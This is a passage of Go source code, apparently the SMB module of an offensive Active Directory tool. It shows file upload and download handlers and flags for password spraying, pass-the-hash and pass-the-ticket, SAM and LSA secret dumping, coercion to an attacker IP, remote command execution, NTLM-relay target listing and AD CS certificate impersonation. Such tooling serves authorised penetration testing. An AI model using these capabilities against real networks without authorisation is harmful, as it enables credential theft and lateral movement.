				out.TreeEntryColored(fmt.Sprintf("%s:%s -> %s (%s)", share, remote, local, fmtSize(uint64(len(data)))), core.ColorGreen, true)
			}
		}

		if smbPutFile != "" {
			local, share, remote, ok := parse3(smbPutFile)
			if !ok {
				out.Failure("[SMB] Put File: expected LOCALPATH:SHARE:REMOTEPATH")
			} else if data, err := os.ReadFile(local); err != nil {
				out.Failure(fmt.Sprintf("[SMB] Put File: %s", err.Error()))
			} else if err := smbspider.PutFile(session, share, remote, data); err != nil {
				out.Failure(fmt.Sprintf("[SMB] Put File: %s", core.FriendlyError(err)))
			} else {
				out.Section("Put File", 1)
				out.TreeEntryColored(fmt.Sprintf("%s -> %s:%s (%s)", local, share, remote, fmtSize(uint64(len(data)))), core.ColorGreen, true)
			}
		}

		out.Flush()
	})

	if smbRelayList != "" {
		if err := os.WriteFile(smbRelayList, []byte(strings.Join(relayHosts, "\n")+"\n"), 0o600); err != nil {
			core.Failure(fmt.Sprintf("[SMB] relay list: %s", err.Error()))
		} else {
			core.Info(fmt.Sprintf("[SMB] wrote %d relay candidate(s) (signing not required) to %s", len(relayHosts), smbRelayList))
		}
	}
}

// parse3 splits a "a:b:c" spec into its three colon-separated parts. Local
// paths come first/last so the share and remote path never need a drive letter.
func parse3(spec string) (a, b, c string, ok bool) {
	parts := strings.SplitN(spec, ":", 3)
	if len(parts) != 3 || parts[0] == "" || parts[1] == "" || parts[2] == "" {
		return "", "", "", false
	}
	return parts[0], parts[1], parts[2], true
}

func fmtSize(n uint64) string {
	switch {
	case n >= 1<<30:
		return fmt.Sprintf("%.1fGB", float64(n)/(1<<30))
	case n >= 1<<20:
		return fmt.Sprintf("%.1fMB", float64(n)/(1<<20))
	case n >= 1<<10:
		return fmt.Sprintf("%.1fKB", float64(n)/(1<<10))
	default:
		return fmt.Sprintf("%dB", n)
	}
}

func fmtDuration(secs uint32) string {
	if secs < 60 {
		return fmt.Sprintf("%ds", secs)
	}
	if secs < 3600 {
		return fmt.Sprintf("%dm%ds", secs/60, secs%60)
	}
	return fmt.Sprintf("%dh%dm", secs/3600, (secs%3600)/60)
}

func init() {
	smbCmd.Flags().StringVarP(&smbTarget, "target", "t", "", "Target IP, hostname, CIDR, or file path")
	smbCmd.Flags().StringVarP(&smbUsername, "username", "u", "", "Username or file of usernames")
	smbCmd.Flags().StringVarP(&smbPassword, "password", "p", "", "Password or file of passwords")
	smbCmd.Flags().StringVarP(&smbHash, "hash", "H", "", "NT hash (format: [LM:]NT)")
	smbCmd.Flags().BoolVar(&smbFromDB, "from-db", false, "Reuse a stored secret from the loot DB for -u when no -p/-H is given (prefers a hash)")
	smbCmd.Flags().BoolVar(&smbTargetsFromDB, "targets-from-db", false, "Add every host already in the loot DB to the target list")
	smbCmd.Flags().BoolVar(&smbNoBruteforce, "no-bruteforce", false, "Pair -u and -p files line by line (user[i]:pass[i]) instead of trying every combination")
	smbCmd.Flags().BoolVar(&smbLocalAuth, "local-auth", false, "Authenticate against the target's local SAM instead of the domain (ignores --domain)")
	smbCmd.Flags().StringVarP(&smbDomain, "domain", "d", "", "Domain")
	smbCmd.Flags().IntVar(&smbPort, "port", 445, "SMB port")
	smbCmd.Flags().IntVar(&smbTimeout, "connect-timeout", 5, "Per-attempt connect/negotiate timeout in seconds (0 = manticore default, <0 = no limit)")
	smbCmd.Flags().BoolVar(&smbNoBanner, "no-banner", false, "Skip the host banner (OS, dialect, SMBv1, signing, null session) shown on login")
	smbCmd.Flags().BoolVar(&smbOneline, "oneline", false, "Render the host banner on a single compact line instead of a tree")
	smbCmd.Flags().BoolVarP(&smbListModules, "list-modules", "L", false, "List available modules and exit")
	smbCmd.Flags().StringSliceVarP(&smbModules, "module", "M", nil, "Run module(s) by name (comma-separated); see -L")
	for _, f := range []string{"target", "username", "password", "hash", "no-bruteforce", "local-auth", "domain", "port", "connect-timeout", "no-banner", "oneline"} {
		smbCmd.Flags().SetAnnotation(f, "group", []string{"Connection"})
	}

	smbCmd.Flags().BoolVarP(&smbKerberos, "kerberos", "k", false, "Authenticate with Kerberos (SPNEGO); uses a ccache/kirbi/keytab/AES key, or derives a TGT from password/hash")
	smbCmd.Flags().StringVar(&smbCCache, "ccache", "", "Path to a Kerberos ccache for pass-the-ticket (implies -k; default: $KRB5CCNAME)")
	smbCmd.Flags().StringVar(&smbKirbi, "kirbi", "", "Path to a .kirbi (KRB-CRED) for pass-the-ticket (implies -k)")
	smbCmd.Flags().StringVar(&smbKeytab, "keytab", "", "Path to a Kerberos keytab for authentication (implies -k)")
	smbCmd.Flags().StringVar(&smbAESKey, "aes-key", "", "Kerberos AES128/AES256 key (hex) for authentication (implies -k)")
	for _, f := range []string{"kerberos", "ccache", "kirbi", "keytab", "aes-key"} {
		smbCmd.Flags().SetAnnotation(f, "group", []string{"Authentication"})
	}

	smbCmd.Flags().BoolVar(&smbCheckShares, "shares", false, "Enumerate all shares via NetrShareEnum with access check (falls back to probing common names if denied)")
	smbCmd.Flags().BoolVar(&smbSAM, "sam", false, "Dump local SAM NT hashes via remote registry (requires local admin)")
	smbCmd.Flags().BoolVar(&smbLSA, "lsa", false, "Dump LSA secrets ($MACHINE.ACC, service accounts, DPAPI) via remote registry (requires local admin)")
	smbCmd.Flags().BoolVar(&smbSecrets, "secrets", false, "Dump both SAM and LSA secrets (= --sam --lsa)")
	smbCmd.Flags().BoolVar(&smbNullSession, "null-session", false, "Check for null/anonymous session")
	smbCmd.Flags().BoolVar(&smbGPPPasswords, "gpp-passwords", false, "Search SYSVOL for GPP cpasswords and decrypt them (MS14-025)")
	smbCmd.Flags().BoolVar(&smbRIDBrute, "rid-brute", false, "Enumerate users/groups via SAMR (RID cycling fallback if enumeration denied)")
	smbCmd.Flags().Uint32Var(&smbRIDStart, "rid-start", 500, "Starting RID for cycling fallback")
	smbCmd.Flags().Uint32Var(&smbRIDEnd, "rid-end", 4000, "Ending RID for cycling fallback")
	smbCmd.Flags().BoolVar(&smbLocalGroups, "local-groups", false, "Enumerate local groups and their members via SAMR+LSA")
	smbCmd.Flags().BoolVar(&smbLoggedOn, "loggedon-users", false, "Enumerate logged-on users via MS-WKST (NetrWkstaUserEnum)")
	smbCmd.Flags().BoolVar(&smbSessions, "sessions", false, "Enumerate active SMB sessions via srvsvc (useful on DCs to spot admin sessions)")
	smbCmd.Flags().StringVar(&smbWhoHasPriv, "who-has-priv", "", `List accounts holding a privilege (e.g. SeDebugPrivilege) or "all" for every non-empty privilege`)
	smbCmd.Flags().BoolVar(&smbServerInfo, "server-info", false, "Query server name, OS version and roles via srvsvc NetrServerGetInfo")
	smbCmd.Flags().BoolVar(&smbEnumServices, "services", false, "Enumerate services via MS-SCMR (svcctl) including binary path and run-as account")
	smbCmd.Flags().BoolVar(&smbEnumAV, "enum-av", false, "Detect installed AV/EDR by matching enumerated services against known signatures")
	smbCmd.Flags().StringVar(&smbServicesFilter, "services-filter", "", `Filter services by state: "running" or "stopped" (default: all)`)
	smbCmd.Flags().BoolVar(&smbCheckAutoLogon, "check-autologon", false, "Read AutoLogon credentials from HKLM\\...\\Winlogon via MS-RRP (winreg)")
	smbCmd.Flags().BoolVar(&smbEnumRPC, "enum-rpc", false, "Enumerate registered RPC endpoints via the endpoint mapper (EPM, port 135 via IPC$)")
	smbCmd.Flags().StringVar(&smbCoerceTo, "coerce-to", "", "Trigger coercion: target authenticates to <attacker_ip> (capture with Responder)")
	smbCmd.Flags().StringVar(&smbCoerceMethod, "coerce-method", "petitpotam", "Coercion method: petitpotam (MS-EFSR), printerbug (MS-RPRN), shadowcoerce (MS-FSRVP) or dfscoerce (MS-DFSNM)")
	smbCmd.Flags().BoolVar(&smbZerologon, "zerologon", false, "Check for Zerologon (CVE-2020-1472) - detection only, does not reset the machine password")
	smbCmd.Flags().BoolVar(&smbLSASettings, "lsa-settings", false, "Read LSA security settings: WDigest, RunAsPPL, LmCompatibilityLevel, null session restrictions")
	smbCmd.Flags().StringVar(&smbExec, "exec", "", "Execute a command on the target (see --exec-method)")
	smbCmd.Flags().StringVar(&smbRelayList, "gen-relay-list", "", "Write hosts that do not require SMB signing (NTLM-relay candidates) to this file")
	smbCmd.Flags().StringVar(&smbGetFile, "get-file", "", "Download a file: SHARE:REMOTEPATH:LOCALPATH")
	smbCmd.Flags().StringVar(&smbPutFile, "put-file", "", "Upload a file: LOCALPATH:SHARE:REMOTEPATH")
	smbCmd.Flags().StringVar(&smbExecMethod, "exec-method", "smbexec", "Execution method: smbexec (MS-SCMR service) or atexec (MS-TSCH scheduled task)")
	smbCmd.Flags().BoolVar(&smbNoOutput, "no-output", false, "Suppress command output (use with --exec for fire-and-forget)")
	smbCmd.Flags().StringVar(&smbSpider, "spider", "", `Recursively list files on a share (e.g. SYSVOL) or "all" for every readable share`)
	smbCmd.Flags().StringVar(&smbSpiderFilter, "spider-filter", "", `Glob pattern to match filenames (e.g. "*.xml", "pass*", default: all files)`)
	smbCmd.Flags().IntVar(&smbSpiderDepth, "depth", 0, "Maximum spider recursion depth (0 = unlimited)")
	smbCmd.Flags().BoolVar(&smbPasswordSpray, "password-spray", false, "Test credentials only (no enumeration) - use with -u file and -p password")
	smbCmd.Flags().BoolVar(&smbContinueOnSuccess, "continue-on-success", false, "During --password-spray, keep testing a user's remaining passwords after a valid one is found (default: stop per user/host)")
	smbCmd.Flags().IntVar(&smbLockoutThreshold, "lockout-threshold", 0, "Domain lockout threshold: during --password-spray, stop at threshold-1 attempts per user/host to avoid locking accounts (0 = disabled)")
	for _, f := range []string{"shares", "sam", "lsa", "secrets", "null-session", "gpp-passwords", "rid-brute", "rid-start", "rid-end", "local-groups", "sessions", "loggedon-users", "who-has-priv", "server-info", "services", "enum-av", "services-filter", "check-autologon", "enum-rpc", "coerce-to", "coerce-method", "zerologon", "lsa-settings", "exec", "exec-method", "no-output", "spider", "spider-filter", "depth", "get-file", "put-file", "gen-relay-list", "password-spray", "continue-on-success", "lockout-threshold"} {
		smbCmd.Flags().SetAnnotation(f, "group", []string{"Enumeration"})
	}

	smbCmd.Flags().BoolVar(&smbReqCert, "req-cert", false, "Request a certificate from an AD CS CA via MS-ICPR (ESC1 with --alt-upn); writes cert/key for PKINIT")
	smbCmd.Flags().StringVar(&smbCA, "ca", "", "CA name for --req-cert (e.g. north-WINTERFELL-CA, from the --adcs output)")
	smbCmd.Flags().StringVar(&smbCertTemplate, "template", "User", "Certificate template for --req-cert")
	smbCmd.Flags().StringVar(&smbAltUPN, "alt-upn", "", "ESC1: UPN to impersonate in the cert SAN (e.g. administrator@domain)")
	for _, f := range []string{"req-cert", "ca", "template", "alt-upn"} {
		smbCmd.Flags().SetAnnotation(f, "group", []string{"ADCS"})
	}

	smbCmd.Flags().StringVar(&smbTimeroastRIDs, "rids", "1-5000", "Timeroast (-M timeroast): RIDs to query (e.g. 1-5000 or 500,1000-1100)")
	smbCmd.Flags().StringVar(&smbTimeroastOut, "rids-out", "", "Timeroast (-M timeroast): append hashcat -m 31300 lines to this file")
	smbCmd.Flags().BoolVar(&smbTimeroastOld, "old-pwd", false, "Timeroast (-M timeroast): request each account's previous password hash")
	for _, f := range []string{"rids", "rids-out", "old-pwd"} {
		smbCmd.Flags().SetAnnotation(f, "group", []string{"Modules"})
	}

	rootCmd.AddCommand(smbCmd)
}
